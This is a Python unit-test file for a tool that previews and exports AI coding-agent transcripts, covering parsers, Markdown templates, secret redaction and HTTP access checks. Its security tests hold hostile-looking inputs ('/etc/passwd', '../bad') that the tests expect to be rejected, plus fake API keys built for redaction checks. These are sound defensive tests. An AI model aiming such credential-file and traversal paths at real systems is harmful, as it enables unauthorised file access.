#!/usr/bin/env python3
"""Unit tests for rex-md-preview (parsers, resume resolution, rendering, security, HTTP)."""

import json
import os
import re
import shutil
import signal
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.parse
import urllib.request
from http.server import ThreadingHTTPServer
from pathlib import Path
from unittest import mock

BIN_DIR = Path(__file__).resolve().parent.parent / "bin"
sys.path.insert(0, str(BIN_DIR))

import md_template  # noqa: E402
import open_preview  # noqa: E402
import server  # noqa: E402


class TestResumeParsing(unittest.TestCase):
    def test_extract_agy_resume(self):
        agent, sid, cwd = open_preview._from_resume_records([
            {
                "chosen": True,
                "program": "agy",
                "cwd": "/work/app",
                "command": ["agy", "--conversation", "c6b88deb-a3d4-4fab-96f0-8923c113d85f"],
            }
        ])
        self.assertEqual(agent, "agy")
        self.assertEqual(sid, "c6b88deb-a3d4-4fab-96f0-8923c113d85f")
        self.assertEqual(cwd, "/work/app")

    def test_extract_codex_resume(self):
        agent, sid, cwd = open_preview._from_resume_records([
            {
                "chosen": True,
                "program": "codex",
                "cwd": "/work/app",
                "command": ["codex", "resume", "--yolo", "01a2acfa-b022-7bd2-a097-c6a48d70f972"],
            }
        ])
        self.assertEqual(agent, "codex")
        self.assertEqual(sid, "01a2acfa-b022-7bd2-a097-c6a48d70f972")
        self.assertEqual(cwd, "/work/app")

    def test_extract_opencode_resume(self):
        agent, sid, _ = open_preview._from_resume_records([
            {
                "chosen": True,
                "program": "opencode",
                "command": ["opencode", "--session=ses_abc123XYZ"],
            }
        ])
        self.assertEqual(agent, "opencode")
        self.assertEqual(sid, "ses_abc123XYZ")

    def test_resume_records_prefer_fg_pid_and_reject_stale_mismatch(self):
        # Multiple records: prefer owner.pid matching foreground process.
        agent, sid, cwd = open_preview._from_resume_records(
            [
                {
                    "chosen": True,
                    "owner": {"pid": 111},
                    "program": "claude",
                    "command": ["claude", "--resume", "11111111-1111-1111-1111-111111111111"],
                },
                {
                    "chosen": False,
                    "owner": {"pid": 222},
                    "program": "agy",
                    "cwd": "/work/live",
                    "command": ["agy", "--conversation", "22222222-2222-2222-2222-222222222222"],
                },
            ],
            fg_pid=222,
            fg_agent="agy",
        )
        self.assertEqual(agent, "agy")
        self.assertEqual(sid, "22222222-2222-2222-2222-222222222222")
        self.assertEqual(cwd, "/work/live")

        # Stale resume record for a different agent must not shadow current foreground agent.
        agent2, sid2, _ = open_preview._from_resume_records(
            [
                {
                    "chosen": True,
                    "owner": {"pid": 999},
                    "program": "claude",
                    "command": ["claude", "--resume", "33333333-3333-3333-3333-333333333333"],
                }
            ],
            fg_pid=444,
            fg_agent="agy",
        )
        self.assertIsNone(agent2)
        self.assertIsNone(sid2)


class TestIosPaneResolution(unittest.TestCase):
    def test_ios_shown_block_handles_split_panes_and_multitab(self):
        if os.environ.get("REX_MD_PREVIEW_LIVE_REX_TESTS") != "1":
            self.skipTest("set REX_MD_PREVIEW_LIVE_REX_TESTS=1 to run Lua inside the live Rex server")
        rex_bin = shutil.which("rex")
        if not rex_bin:
            self.skipTest("rex CLI not available")
        init_lua = str(BIN_DIR.parent / "init.lua")
        lua_script = f"""
local mod = dofile({json.dumps(init_lua)})
local ios = "client:ios"
local mac = "client:mac"
local sid = "session:s1"

local function run_case(ctx, blocks, sizes, windows, active_window_id)
  return mod._ios_shown_block(ctx, {{
    list_blocks = function() return {{ blocks = blocks }} end,
    get_size = function(_, bid) return sizes[bid] end,
    get_view = function() return {{ windows = windows, active_window_id = active_window_id }} end,
  }})
end

-- Case 1: Split window, both owned by iOS, Mac focused right pane, ONLY left pane sized by iOS
local b1 = run_case(
  {{ session_id = sid, client_id = ios, block_id = "block:right" }},
  {{
    {{ block_id = "block:left", owner = ios, placement = "placed", window_id = "win:1", creator_name = "com.superlogical.terminal" }},
    {{ block_id = "block:right", owner = ios, placement = "placed", window_id = "win:1", creator_name = "com.superlogical.terminal" }},
  }},
  {{
    ["block:left"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T06:54:54.45362-08:00" }}, {{ client_id = mac, updated_at = "2026-12-25T06:52:45-08:00" }} }} }},
    ["block:right"] = {{ desired = {{ {{ client_id = mac, updated_at = "2026-12-25T06:52:46-08:00" }} }} }},
  }},
  {{ {{ window_id = "win:1", focused_block_id = "block:right" }} }}
)
assert(b1 == "block:left", "case1 expected block:left, got " .. tostring(b1))

-- Case 2: Split window, iOS sized both panes; ctx.block_id is already iOS-sized so
-- switching back to it without refreshing size.desired must still keep ctx.block_id
local b2 = run_case(
  {{ session_id = sid, client_id = ios, block_id = "block:right" }},
  {{
    {{ block_id = "block:left", owner = ios, placement = "placed", window_id = "win:1", creator_name = "com.superlogical.terminal" }},
    {{ block_id = "block:right", owner = ios, placement = "placed", window_id = "win:1", creator_name = "com.superlogical.terminal" }},
  }},
  {{
    ["block:left"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T06:55:10-08:00" }} }} }},
    ["block:right"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T06:50:00-08:00" }} }} }},
  }},
  {{ {{ window_id = "win:1", focused_block_id = "block:right" }} }},
  "win:1"
)
assert(b2 == "block:right", "case2 expected block:right, got " .. tostring(b2))

-- Case 3: Split window, Rex iOS explicitly passes client-local ctx.block_id differing from server focus
local b3 = run_case(
  {{ session_id = sid, client_id = ios, block_id = "block:left" }},
  {{
    {{ block_id = "block:left", owner = ios, placement = "placed", window_id = "win:1", creator_name = "com.superlogical.terminal" }},
    {{ block_id = "block:right", owner = ios, placement = "placed", window_id = "win:1", creator_name = "com.superlogical.terminal" }},
  }},
  {{
    ["block:left"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T06:50:00-08:00" }} }} }},
    ["block:right"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T06:52:00-08:00" }} }} }},
  }},
  {{ {{ window_id = "win:1", focused_block_id = "block:right" }} }}
)
assert(b3 == "block:left", "case3 expected block:left, got " .. tostring(b3))

-- Case 4: Multi-tab switch back to tab1 without refreshing size.desired must still trust ctx.block_id
local b4 = run_case(
  {{ session_id = sid, client_id = ios, block_id = "block:tab1" }},
  {{
    {{ block_id = "block:tab1", owner = ios, placement = "placed", window_id = "win:1", creator_name = "com.superlogical.terminal" }},
    {{ block_id = "block:tab2", owner = ios, placement = "placed", window_id = "win:2", creator_name = "com.superlogical.terminal" }},
  }},
  {{
    ["block:tab1"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T06:40:00-08:00" }} }} }},
    ["block:tab2"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T06:55:00-08:00" }} }} }},
  }},
  {{
    {{ window_id = "win:1", focused_block_id = "block:tab1" }},
    {{ window_id = "win:2", focused_block_id = "block:tab2" }},
  }},
  "win:1"
)
assert(b4 == "block:tab1", "case4 expected block:tab1, got " .. tostring(b4))

-- Case 5: Mac temporarily reclaimed owner on left pane while iOS still owns never-sized right pane
local b5 = run_case(
  {{ session_id = sid, client_id = ios, block_id = "block:right" }},
  {{
    {{ block_id = "block:left", owner = mac, placement = "placed", window_id = "win:1", creator_name = "com.superlogical.terminal" }},
    {{ block_id = "block:right", owner = ios, placement = "placed", window_id = "win:1", creator_name = "com.superlogical.terminal" }},
  }},
  {{
    ["block:left"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T06:54:54-08:00" }} }} }},
    ["block:right"] = {{ desired = {{ {{ client_id = mac, updated_at = "2026-12-25T06:52:46-08:00" }} }} }},
  }},
  {{ {{ window_id = "win:1", focused_block_id = "block:right" }} }}
)
assert(b5 == "block:left", "case5 expected block:left, got " .. tostring(b5))

-- Case 6: Cross-window client-local ctx.block_id (Mac-owned tab keeps stale size.desired while
-- another window marked active_window_id has a newer iOS size.desired timestamp)
local b6 = run_case(
  {{ session_id = sid, client_id = ios, block_id = "block:cur_tab" }},
  {{
    {{ block_id = "block:cur_tab", owner = mac, placement = "placed", window_id = "win:cur", creator_name = "com.superlogical.terminal" }},
    {{ block_id = "block:other_tab", owner = ios, placement = "placed", window_id = "win:other", creator_name = "com.superlogical.terminal" }},
  }},
  {{
    ["block:cur_tab"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T10:42:19-08:00" }}, {{ client_id = mac, updated_at = "2026-12-25T10:31:54-08:00" }} }} }},
    ["block:other_tab"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T11:02:27-08:00" }} }} }},
  }},
  {{
    {{ window_id = "win:cur", focused_block_id = "block:cur_tab" }},
    {{ window_id = "win:other", focused_block_id = "block:other_tab" }},
  }},
  "win:other"
)
assert(b6 == "block:cur_tab", "case6 expected block:cur_tab, got " .. tostring(b6))

-- Case 7: Regression for active_window_id matching ctx.block_id's window AND win_focused
-- matching ctx.block_id, where Mac owns the pane (stale iOS timestamp) while a sibling pane
-- and another tab have newer iOS size.desired timestamps.
local b7 = run_case(
  {{ session_id = sid, client_id = ios, block_id = "block:target" }},
  {{
    {{ block_id = "block:target", owner = mac, placement = "placed", window_id = "win:195", creator_name = "com.superlogical.terminal" }},
    {{ block_id = "block:sibling", owner = nil, placement = "placed", window_id = "win:195", creator_name = "com.superlogical.terminal" }},
    {{ block_id = "block:other", owner = mac, placement = "placed", window_id = "win:193", creator_name = "com.superlogical.terminal" }},
  }},
  {{
    ["block:target"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T12:26:15.077012-08:00" }}, {{ client_id = mac, updated_at = "2026-12-25T06:06:54-08:00" }} }} }},
    ["block:sibling"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T12:26:53.029488-08:00" }} }} }},
    ["block:other"] = {{ desired = {{ {{ client_id = ios, updated_at = "2026-12-25T12:27:42.656137-08:00" }} }} }},
  }},
  {{
    {{ window_id = "win:195", focused_block_id = "block:target" }},
    {{ window_id = "win:193", focused_block_id = "block:other" }},
  }},
  "win:195"
)
assert(b7 == "block:target", "case7 expected block:target, got " .. tostring(b7))

return {{ ok = true }}
"""
        res = subprocess.run(
            [rex_bin, "do", "--json", "-e", lua_script],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            timeout=10,
        )
        self.assertEqual(res.returncode, 0, msg=res.stderr or res.stdout)
        self.assertEqual(json.loads(res.stdout), {"ok": True})


class TestParsersAndRendering(unittest.TestCase):
    def test_parse_agy_and_render_table_without_colgroup(self):
        with tempfile.TemporaryDirectory() as td:
            fp = Path(td) / "transcript_full.jsonl"
            records = [
                {"type": "USER_INPUT", "created_at": "2026-12-25T10:00:00Z", "content": "<USER_REQUEST>\nShow table\n</USER_REQUEST>"},
                {
                    "type": "PLANNER_RESPONSE",
                    "created_at": "2026-12-25T10:00:05Z",
                    "thinking": "Planning table",
                    "content": "| Col A | Col B |\n| --- | --- |\n| one | two |",
                    "tool_calls": [{"name": "run_command", "args": {"CommandLine": "ls -la"}}],
                },
            ]
            fp.write_text("\n".join(json.dumps(r) for r in records) + "\n", encoding="utf-8")
            turns = server._parse_agy(str(fp))
            self.assertEqual(len(turns), 1)
            self.assertEqual(turns[0]["prompt"], "Show table")
            self.assertEqual(turns[0]["thinking"], ["Planning table"])
            self.assertEqual(turns[0]["tools"][0]["body"], "ls -la")

            rendered = server._render_markdown(turns[0]["replies"][0])
            self.assertIn("<table", rendered)
            self.assertNotIn("<colgroup", rendered)
            self.assertIn("Col A", rendered)

    def test_parse_claude(self):
        with tempfile.TemporaryDirectory() as td:
            fp = Path(td) / "sess.jsonl"
            records = [
                {"type": "user", "timestamp": "2026-12-25T10:00:00Z", "message": {"role": "user", "content": "Hello <system-reminder>secret</system-reminder>"}},
                {"type": "assistant", "timestamp": "2026-12-25T10:00:02Z", "message": {"role": "assistant", "content": [{"type": "text", "text": "Hi there"}]}},
                {"type": "user", "isCompactSummary": True, "timestamp": "2026-12-25T10:00:03Z", "message": {"role": "user", "content": "This session is being continued"}},
            ]
            fp.write_text("\n".join(json.dumps(r) for r in records) + "\n", encoding="utf-8")
            turns = server._parse_claude(str(fp))
            self.assertEqual(len(turns), 1)
            self.assertEqual(turns[0]["prompt"], "Hello")
            self.assertEqual(turns[0]["replies"], ["Hi there"])

    def test_parse_claude_mixed_tool_result_and_followup_text(self):
        with tempfile.TemporaryDirectory() as td:
            fp = Path(td) / "mixed.jsonl"
            records = [
                {"type": "user", "timestamp": "2026-12-25T10:00:00Z", "message": {"role": "user", "content": "Initial task"}},
                {
                    "type": "assistant",
                    "timestamp": "2026-12-25T10:00:01Z",
                    "message": {
                        "role": "assistant",
                        "content": [
                            {"type": "tool_use", "id": "t1", "name": "Bash", "input": {"command": "echo ok"}},
                            {"type": "text", "text": "First reply"},
                        ],
                    },
                },
                # Result-only user message stays on turn 1
                {
                    "type": "user",
                    "timestamp": "2026-12-25T10:00:02Z",
                    "message": {
                        "role": "user",
                        "content": [{"type": "tool_result", "tool_use_id": "t1", "content": "ok"}],
                    },
                },
                # Mixed tool_result + follow-up text attaches tool_result to turn 1 AND starts turn 2
                {
                    "type": "user",
                    "timestamp": "2026-12-25T10:00:03Z",
                    "message": {
                        "role": "user",
                        "content": [
                            {"type": "tool_result", "tool_use_id": "t1", "content": "second output"},
                            {"type": "text", "text": "Follow-up question"},
                        ],
                    },
                },
                {
                    "type": "assistant",
                    "timestamp": "2026-12-25T10:00:04Z",
                    "message": {"role": "assistant", "content": [{"type": "text", "text": "Second reply"}]},
                },
            ]
            fp.write_text("\n".join(json.dumps(r) for r in records) + "\n", encoding="utf-8")
            turns = server._parse_claude(str(fp))
            self.assertEqual(len(turns), 2)
            self.assertEqual(turns[0]["prompt"], "Initial task")
            self.assertEqual(turns[0]["replies"], ["First reply"])
            self.assertEqual(len(turns[0]["tools"]), 1)
            self.assertEqual(turns[0]["tools"][0]["name"], "Bash")
            self.assertEqual(turns[0]["tools"][0]["category"], "shell")
            self.assertEqual(turns[0]["tools"][0]["output"], "ok\n\nsecond output")
            self.assertEqual(turns[1]["prompt"], "Follow-up question")
            self.assertEqual(turns[1]["replies"], ["Second reply"])

    def test_parse_opencode_v1_batch_and_session_cache(self):
        with tempfile.TemporaryDirectory() as td:
            xdg = Path(td) / "xdg"
            db_dir = xdg / "opencode"
            db_dir.mkdir(parents=True)
            db_path = db_dir / "opencode.db"
            conn = sqlite3.connect(str(db_path))
            try:
                conn.executescript(
                    """
                    CREATE TABLE session (id TEXT PRIMARY KEY, title TEXT, directory TEXT, time_updated REAL);
                    CREATE TABLE message (id TEXT PRIMARY KEY, session_id TEXT, data TEXT, time_created REAL);
                    CREATE TABLE part (id TEXT PRIMARY KEY, message_id TEXT, data TEXT, time_created REAL);
                    """
                )
                conn.execute("INSERT INTO session VALUES ('ses_v1test', 'V1 Title', '/tmp', 1700000000)")
                conn.execute("INSERT INTO message VALUES ('m1', 'ses_v1test', '{\"role\":\"user\"}', 1700000001)")
                conn.execute("INSERT INTO part VALUES ('p1', 'm1', '{\"type\":\"text\",\"text\":\"Ask v1\"}', 1700000001)")
                conn.execute("INSERT INTO message VALUES ('m2', 'ses_v1test', '{\"role\":\"assistant\"}', 1700000002)")
                conn.execute("INSERT INTO part VALUES ('p2', 'm2', '{\"type\":\"text\",\"text\":\"Answer v1\"}', 1700000002)")
                conn.commit()
            finally:
                conn.close()

            with mock.patch.dict(os.environ, {"XDG_DATA_HOME": str(xdg)}):
                with server._SESSION_CACHE_LOCK:
                    server._SESSION_CACHE.clear()
                with mock.patch.object(server, "_parse_opencode_with_meta", wraps=server._parse_opencode_with_meta) as spy:
                    turns1, title1, _ = server._load_session("opencode", "ses_v1test")
                    turns2, title2, _ = server._load_session("opencode", "ses_v1test")
                    self.assertEqual(spy.call_count, 1)
                self.assertEqual(title1, "V1 Title")
                self.assertEqual(title2, "V1 Title")
                self.assertEqual(len(turns1), 1)
                self.assertEqual(turns1[0]["prompt"], "Ask v1")
                self.assertEqual(turns1[0]["replies"], ["Answer v1"])
                self.assertEqual(len(turns2), 1)

    def test_session_cache_reuses_unchanged_file_and_invalidates_on_write(self):
        with tempfile.TemporaryDirectory() as td:
            proj = Path(td) / "projects" / "demo"
            proj.mkdir(parents=True)
            fp = proj / "s1.jsonl"
            fp.write_text(
                json.dumps({"type": "user", "timestamp": "2026-12-25T10:00:00Z", "message": {"role": "user", "content": "One"}})
                + "\n"
                + json.dumps({"type": "assistant", "timestamp": "2026-12-25T10:00:01Z", "message": {"role": "assistant", "content": [{"type": "text", "text": "R1"}]}})
                + "\n",
                encoding="utf-8",
            )
            with mock.patch.dict(os.environ, {"CLAUDE_CONFIG_DIR": td}):
                with server._SESSION_CACHE_LOCK:
                    server._SESSION_CACHE.clear()
                with mock.patch.object(server, "_parse_claude_with_meta", wraps=server._parse_claude_with_meta) as spy:
                    t1, _, _ = server._load_session("claude", str(fp))
                    t2, _, _ = server._load_session("claude", str(fp))
                    self.assertEqual(len(t1), 1)
                    self.assertEqual(len(t2), 1)
                    self.assertEqual(spy.call_count, 1)

                    # Append a second turn -> file size changes -> cache invalidates
                    with open(fp, "a", encoding="utf-8") as f:
                        f.write(
                            json.dumps({"type": "user", "timestamp": "2026-12-25T10:01:00Z", "message": {"role": "user", "content": "Two"}})
                            + "\n"
                        )
                    t3, _, _ = server._load_session("claude", str(fp))
                    self.assertEqual(len(t3), 2)
                    self.assertEqual(spy.call_count, 2)

    def test_live_poll_js_is_serial_not_interval(self):
        self.assertIn("pollInFlight", server.PAGE_JS)
        self.assertIn("schedulePoll", server.PAGE_JS)
        self.assertNotIn("setInterval(", server.PAGE_JS)

    def test_parse_codex(self):
        with tempfile.TemporaryDirectory() as td:
            fp = Path(td) / "rollout.jsonl"
            records = [
                {"type": "response_item", "timestamp": "2026-12-25T10:00:00Z", "payload": {"type": "message", "role": "user", "content": [{"type": "input_text", "text": "Fix bug"}]}},
                {"type": "response_item", "timestamp": "2026-12-25T10:00:05Z", "payload": {"type": "message", "role": "assistant", "content": [{"type": "output_text", "text": "Done"}]}},
            ]
            fp.write_text("\n".join(json.dumps(r) for r in records) + "\n", encoding="utf-8")
            turns = server._parse_codex(str(fp))
            self.assertEqual(len(turns), 1)
            self.assertEqual(turns[0]["prompt"], "Fix bug")
            self.assertEqual(turns[0]["replies"], ["Done"])

    def test_parsers_extract_metadata_paired_tools_and_diffs(self):
        with tempfile.TemporaryDirectory() as td:
            # 1) agy: FIFO tool pairing + edit_file diff + non-zero exit_code error
            agy_fp = Path(td) / "transcript_full.jsonl"
            agy_records = [
                {"type": "USER_INPUT", "created_at": "2026-12-25T10:00:00Z", "content": "<USER_REQUEST>\nRefactor app\n</USER_REQUEST>"},
                {
                    "type": "PLANNER_RESPONSE",
                    "created_at": "2026-12-25T10:00:02Z",
                    "model": "gemini-4-neon",
                    "thinking": "Check diff",
                    "content": "Updated app.py",
                    "tool_calls": [
                        {"name": "edit_file", "args": {"Path": "src/app.py", "Target": "x = 1\n", "Replacement": "x = 2\n"}},
                        {"name": "run_command", "args": {"CommandLine": "pytest -q"}},
                    ],
                },
                {"type": "GENERIC", "created_at": "2026-12-25T10:00:03Z", "status": "DONE", "content": "Applied edit"},
                {"type": "GENERIC", "created_at": "2026-12-25T10:00:04Z", "status": "DONE", "exit_code": 1, "content": "1 failed"},
            ]
            agy_fp.write_text("\n".join(json.dumps(r) for r in agy_records) + "\n", encoding="utf-8")
            agy_turns, agy_raw = server._parse_agy_with_meta(str(agy_fp))
            agy_meta = server._finalize_meta("agy", str(agy_fp), agy_turns, agy_raw)
            self.assertEqual(agy_meta["model"], "gemini-4-neon")
            self.assertEqual(agy_meta["files_touched"], ["src/app.py"])
            self.assertEqual(agy_meta["error_count"], 1)
            self.assertEqual(agy_turns[0]["tools"][0]["category"], "edit")
            self.assertIn("-x = 1", agy_turns[0]["tools"][0]["diff"])
            self.assertIn("+x = 2", agy_turns[0]["tools"][0]["diff"])
            self.assertEqual(agy_turns[0]["tools"][1]["status"], "error")
            self.assertEqual(agy_turns[0]["tools"][1]["output"], "1 failed")

            # 2) codex: session_meta + turn_context + apply_patch + error exit code
            codex_fp = Path(td) / "rollout-11111111-1111-1111-1111-111111111111.jsonl"
            codex_records = [
                {"type": "session_meta", "timestamp": "2026-12-25T11:00:00Z", "payload": {"id": "11111111-1111-1111-1111-111111111111", "cwd": "/work/demo", "cli_version": "0.177.4", "git": {"branch": "feat/md"}}},
                {"type": "turn_context", "timestamp": "2026-12-25T11:00:01Z", "payload": {"model": "gpt-6.3-astra"}},
                {"type": "response_item", "timestamp": "2026-12-25T11:00:02Z", "payload": {"type": "message", "role": "user", "content": [{"type": "input_text", "text": "Patch server"}]}},
                {"type": "response_item", "timestamp": "2026-12-25T11:00:03Z", "payload": {"type": "custom_tool_call", "call_id": "c1", "name": "apply_patch", "input": "*** Begin Patch\n*** Update File: bin/server.py\n@@\n-old\n+new\n*** End Patch"}},
                {"type": "response_item", "timestamp": "2026-12-25T11:00:04Z", "payload": {"type": "custom_tool_call_output", "call_id": "c1", "output": "Success"}},
                {"type": "response_item", "timestamp": "2026-12-25T11:00:05Z", "payload": {"type": "message", "role": "assistant", "content": [{"type": "output_text", "text": "Patched."}]}},
            ]
            codex_fp.write_text("\n".join(json.dumps(r) for r in codex_records) + "\n", encoding="utf-8")
            c_turns, c_raw = server._parse_codex_with_meta(str(codex_fp))
            c_meta = server._finalize_meta("codex", str(codex_fp), c_turns, c_raw)
            self.assertEqual(c_meta["model"], "gpt-6.3-astra")
            self.assertEqual(c_meta["cwd"], "/work/demo")
            self.assertEqual(c_meta["git_branch"], "feat/md")
            self.assertEqual(c_meta["files_touched"], ["bin/server.py"])
            self.assertEqual(c_meta["resume_command"], "codex resume 11111111-1111-1111-1111-111111111111")
            self.assertIn("*** Update File: bin/server.py", c_turns[0]["tools"][0]["diff"])


class TestMarkdownTemplates(unittest.TestCase):
    def _sample_session(self):
        turns = [
            {
                "prompt": "Fix auth bug and keep ``` fenced code intact",
                "timestamp": "12-25 10:00",
                "thinking": ["Inspect login.py first"],
                "tools": [
                    server._make_tool_call(
                        "edit_file",
                        {"Path": "src/login.py", "Target": "secure = False\n", "Replacement": "secure = True\n"},
                        output="Updated ```snippet```\nAPI_KEY=supersecretvalue123456",
                        is_error=False,
                    ),
                    server._make_tool_call(
                        "run_command",
                        {"CommandLine": "pytest tests/test_auth.py"},
                        output="FAILED 1 test",
                        is_error=True,
                    ),
                ],
                "replies": ["Enabled `secure = True` in `src/login.py`."],
            },
            {
                "prompt": "Run tests again",
                "timestamp": "12-25 10:02",
                "thinking": [],
                "tools": [],
                "replies": ["All tests pass."],
            },
            {
                "prompt": "Summarize changes",
                "timestamp": "12-25 10:05",
                "thinking": [],
                "tools": [],
                "replies": ["Summary ready."],
            },
        ]
        meta = server._finalize_meta(
            "claude",
            "/Users/me/.claude/projects/demo/22222222-2222-2222-2222-222222222222.jsonl",
            turns,
            {
                "session_id": "22222222-2222-2222-2222-222222222222",
                "title": "Fix auth bug",
                "model": "claude-sonnet-5-6",
                "cwd": "/Users/me/work/demo",
                "git_branch": "main",
                "started_at": "2026-12-25T10:00:00Z",
                "ended_at": "2026-12-25T10:05:00Z",
                "mtime": 1798190000.0,
            },
        )
        return turns, meta

    def test_all_four_templates_and_dynamic_fences(self):
        turns, meta = self._sample_session()

        # 1) standard: frontmatter + TOC (3 turns) + collapsible details + dynamic 4-backtick fence + diff
        std, _ = md_template.render_session_markdown(turns, meta, template="standard", scope="all")
        self.assertIn('schema: "rex-session-md/v1"', std)
        self.assertIn('git_branch: "main"', std)
        self.assertIn('  - "src/login.py"', std)
        self.assertIn("## Contents", std)
        self.assertIn("[Turn 1](#turn-1)", std)
        self.assertIn("<details>\n<summary>Thinking</summary>", std)
        self.assertIn("```diff\n--- a/src/login.py", std)
        # Tool output contained triple backticks -> fenced with 4 backticks
        self.assertIn("````\nUpdated ```snippet```", std)

        # 2) clean: compact frontmatter, no thinking/tools by default
        clean, _ = md_template.render_session_markdown(turns, meta, template="clean", scope="all")
        self.assertNotIn("<details>", clean)
        self.assertNotIn("Inspect login.py first", clean)
        self.assertIn("## User [12-25 10:00]", clean)
        self.assertIn("## Assistant [12-25 10:00]", clean)

        # 3) obsidian: tags + callouts (abstract for thinking, example/failure for tools)
        obs, _ = md_template.render_session_markdown(turns, meta, template="obsidian", scope="all")
        self.assertIn('  - "agent/claude"', obs)
        self.assertIn("> [!info] Session Info", obs)
        self.assertIn("> [!quote] User", obs)
        self.assertIn("> [!abstract]- Thinking", obs)
        self.assertIn("> [!example]- Tool [edit]:", obs)
        self.assertIn("> [!failure]- Tool [shell]:", obs)

        # 4) handoff: deterministic snapshot + files touched + commands + timeline + latest exchange
        ho, _ = md_template.render_session_markdown(turns, meta, template="handoff", scope="all")
        self.assertIn('schema: "rex-session-handoff/v1"', ho)
        self.assertIn("## Session Snapshot", ho)
        self.assertIn("## Files Touched", ho)
        self.assertIn("- `src/login.py`", ho)
        self.assertIn("## Key Commands & Edits", ho)
        self.assertIn("## User Requests Timeline", ho)
        self.assertIn("## Latest Exchange (Turn 3)", ho)
        self.assertIn("Summary ready.", ho)

    def test_secret_redaction_and_safe_export_filename(self):
        ant_tok = "sk" + "-ant-api03-abcdefghijklmnopqrstuvwx"
        aws_secret = "wJalrXUtn" + "FEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
        stripe_tok = "sk" + "_live_1234567890abcdefghijklmnop"
        hf_tok = "hf" + "_abcdefghijklmnopqrstuvwxyz1234"
        npm_tok = "npm" + "_abcdefghijklmnopqrstuvwxyz1234"
        asia_tok = "AS" + "IA1234567890ABCDEF"
        sample = (
            "Authorization: Bearer abcdefghijklmnopqrstuvwx123456\n"
            "Authorization: Basic dXNlcjpzZWNyZXRwYXNz\n"
            f"token = {ant_tok}\n"
            "API_KEY=my_very_secret_key_value_999\n"
            '"password": "hunter2_secret_value"\n'
            '"api_key":"json_secret_value_12345"\n'
            f"AWS_SECRET_ACCESS_KEY={aws_secret}\n"
            "postgres://dbuser:supersecretpass@db.example/app\n"
            f"{stripe_tok}\n"
            f"{hf_tok}\n"
            f"{npm_tok}\n"
            f"{asia_tok}\n"
            "token: standalone_secret_token_9876\n"
            "max_tokens: 123456789012\n"
            "approx_tokens: 500000000000\n"
            "token: true\n"
            "API_KEY=[REDACTED]\n"
            "normal text: hello world"
        )
        redacted, count = md_template.redact_secrets(sample)
        self.assertGreaterEqual(count, 13)
        self.assertIn("Bearer [REDACTED]", redacted)
        self.assertIn("Basic [REDACTED]", redacted)
        self.assertIn("API_KEY=[REDACTED]", redacted)
        self.assertNotIn(ant_tok, redacted)
        self.assertNotIn("hunter2_secret_value", redacted)
        self.assertNotIn("json_secret_value_12345", redacted)
        self.assertNotIn(aws_secret, redacted)
        self.assertIn("postgres://dbuser:[REDACTED]@db.example/app", redacted)
        self.assertNotIn(stripe_tok, redacted)
        self.assertNotIn(hf_tok, redacted)
        self.assertNotIn(npm_tok, redacted)
        self.assertNotIn(asia_tok, redacted)
        self.assertNotIn("standalone_secret_token_9876", redacted)
        self.assertIn("max_tokens: 123456789012", redacted)
        self.assertIn("approx_tokens: 500000000000", redacted)
        self.assertIn("token: true", redacted)
        self.assertIn("normal text: hello world", redacted)

        # Handoff with scope=one and include_tools=False must exclude earlier turns and tools.
        turns = [
            {
                "prompt": "First turn secret prompt",
                "timestamp": "10:00",
                "replies": ["First reply"],
                "thinking": [],
                "tools": [{
                    "kind": "call",
                    "name": "run_command",
                    "category": "shell",
                    "summary": "echo turn1",
                    "status": "ok",
                    "input": "echo turn1",
                    "lang": "bash",
                    "output": "turn1",
                    "output_lines": 1,
                    "diff": "",
                    "file_path": "",
                    "file_paths": [],
                }],
            },
            {
                "prompt": "Second turn prompt",
                "timestamp": "10:05",
                "replies": ["Second reply"],
                "thinking": [],
                "tools": [{
                    "kind": "call",
                    "name": "edit_file",
                    "category": "edit",
                    "summary": "app.py",
                    "status": "ok",
                    "input": "",
                    "lang": "",
                    "output": "",
                    "output_lines": 0,
                    "diff": "",
                    "file_path": "app.py",
                    "file_paths": ["app.py"],
                }],
            },
        ]
        meta = server._finalize_meta("codex", "/tmp/t.jsonl", turns, {"title": "Scoped Handoff"})
        ho_one, _ = md_template.render_session_markdown(
            turns, meta, template="handoff", scope="one", turn_index=2, include_tools=False
        )
        self.assertNotIn("First turn secret prompt", ho_one)
        self.assertNotIn("echo turn1", ho_one)
        self.assertNotIn("## Files Touched", ho_one)
        self.assertNotIn("## Key Commands & Edits", ho_one)
        self.assertIn('scope: "one"', ho_one)
        self.assertIn("turn: 2", ho_one)
        self.assertIn("Second turn prompt", ho_one)

        fname = md_template.export_filename(
            {"started_at": "2026-12-25T10:00:00Z", "title": "../Fix / auth: bug?", "session_id": "abcdef1234567890"},
            template="obsidian",
        )
        self.assertTrue(fname.startswith("2026-12-25-"))
        self.assertTrue(fname.endswith("-34567890-obsidian.md"))
        self.assertNotIn("/", fname)
        self.assertNotIn("..", fname)


class TestSecurityAndHttp(unittest.TestCase):
    def test_whitelist_rejects_arbitrary_paths(self):
        self.assertFalse(server._is_allowed_target("agy", "/etc/passwd"))
        self.assertFalse(server._is_allowed_target("claude", "/tmp/evil.jsonl"))
        self.assertFalse(server._is_allowed_target("opencode", "../bad"))
        self.assertTrue(server._is_allowed_target("opencode", "ses_valid123"))

    def test_http_token_and_forwarded_host(self):
        token = "test-token-1234567890"
        httpd = ThreadingHTTPServer(("127.0.0.1", 0), server._make_handler(token))
        port = httpd.server_address[1]
        t = threading.Thread(target=httpd.serve_forever, daemon=True)
        t.start()
        try:
            # Wrong token -> 403
            with self.assertRaises(urllib.error.HTTPError) as ctx:
                urllib.request.urlopen(f"http://127.0.0.1:{port}/api/health?token=wrong", timeout=2)
